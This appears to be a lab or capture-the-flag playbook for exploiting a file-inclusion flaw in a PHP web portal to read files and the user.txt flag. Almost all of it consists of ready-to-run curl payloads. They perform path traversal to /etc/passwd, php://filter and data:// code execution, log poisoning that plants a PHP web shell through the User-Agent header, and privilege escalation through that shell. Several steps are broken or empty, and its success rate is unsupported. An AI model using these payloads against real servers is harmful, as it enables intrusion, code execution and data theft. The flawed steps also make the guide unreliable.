# Method 9: File Inclusion (Advanced - 25-40 min)

## 🎯 Overview
Exploit potential file inclusion vulnerabilities in web application.

## 🔑 Prerequisites
- Web application testing knowledge
- File inclusion techniques
- PHP knowledge

## 🛠️ Steps

### Step 1: Identify File Inclusion Points
```bash
# Check web application parameters
curl http://<IP>/portal/index.php?file=test
curl http://<IP>/portal/index.php?page=home
curl http://<IP>/portal/index.php?include=config
```

### Step 2: Test LFI Vulnerabilities

#### Method A: Path Traversal
```bash
# Test directory traversal
curl "http://<IP>/portal/index.php?file=../../../../etc/passwd"
curl "http://<IP>/portal/index.php?file=../../../../home/nexus/user.txt"
```

#### Method B: PHP Wrapper
```bash
# Test PHP filter wrapper
curl "http://<IP>/portal/index.php?file=php://filter/read=convert.base64-encode/resource=/etc/passwd"
curl "http://<IP>/portal/index.php?file=php://filter/read=convert.base64-encode/resource=/home/nexus/user.txt"
```

#### Method C: Data URI
```bash
# Test data URI
curl "http://<IP>/portal/index.php?file=data://text/plain,<?php system('whoami'); ?>"
```

### Step 3: Exploit File Inclusion

#### Method A: Log Poisoning
```bash
# Poison access logs
curl "http://<IP>/portal/index.php?file=../../../../var/log/apache2/access.log"
# Include PHP code in User-Agent header
curl -A "<?php system(\$_GET['cmd']); ?>" "http://<IP>/portal/index.php?file=../../../../var/log/apache2/access.log&cmd=id"
```

#### Method B: Session Injection
```bash
# Poison session files
curl "http://<IP>/portal/index.php?file=../../../../var/lib/php/sessions/sess_123456"
# Include malicious PHP code
```

#### Method C: Upload Inclusion
```bash
# Include uploaded files
curl "http://<IP>/portal/index.php?file=../../../../tmp/uploaded_shell.php"
```

### Step 4: Shell Access
```bash
# Execute commands through included file
curl "http://<IP>/portal/index.php?file=../../../../var/log/apache2/access.log&cmd=ls -la"
curl "http://<IP>/portal/index.php?file=../../../../var/log/apache2/access.log&cmd=cat /home/nexus/user.txt"
```

### Step 5: Privilege Escalation
```bash
# Use shell to escalate
curl "http://<IP>/portal/index.php?file=../../../../var/log/apache2/access.log&cmd=/home/nexus/bin/bash -p"

# Or combine with SUID method
curl "http://<IP>/portal/index.php?file=../../../../var/log/apache2/access.log&cmd=find /home/nexus/bin -perm -u=s -exec /bin/bash \;"
```

## 📊 Success Rate
- **Difficulty**: Advanced
- **Success Rate**: 40%
- **Time Required**: 25-40 minutes

## 💡 Tips
- Look for file parameters in URLs
- Test common LFI payloads
- Check for log poisoning opportunities
- Combine with other methods for better success

## ⚠️ Notes
- File inclusion may not exist in current setup
- Requires vulnerable PHP code
- Often combined with other techniques
- Success depends on server configuration
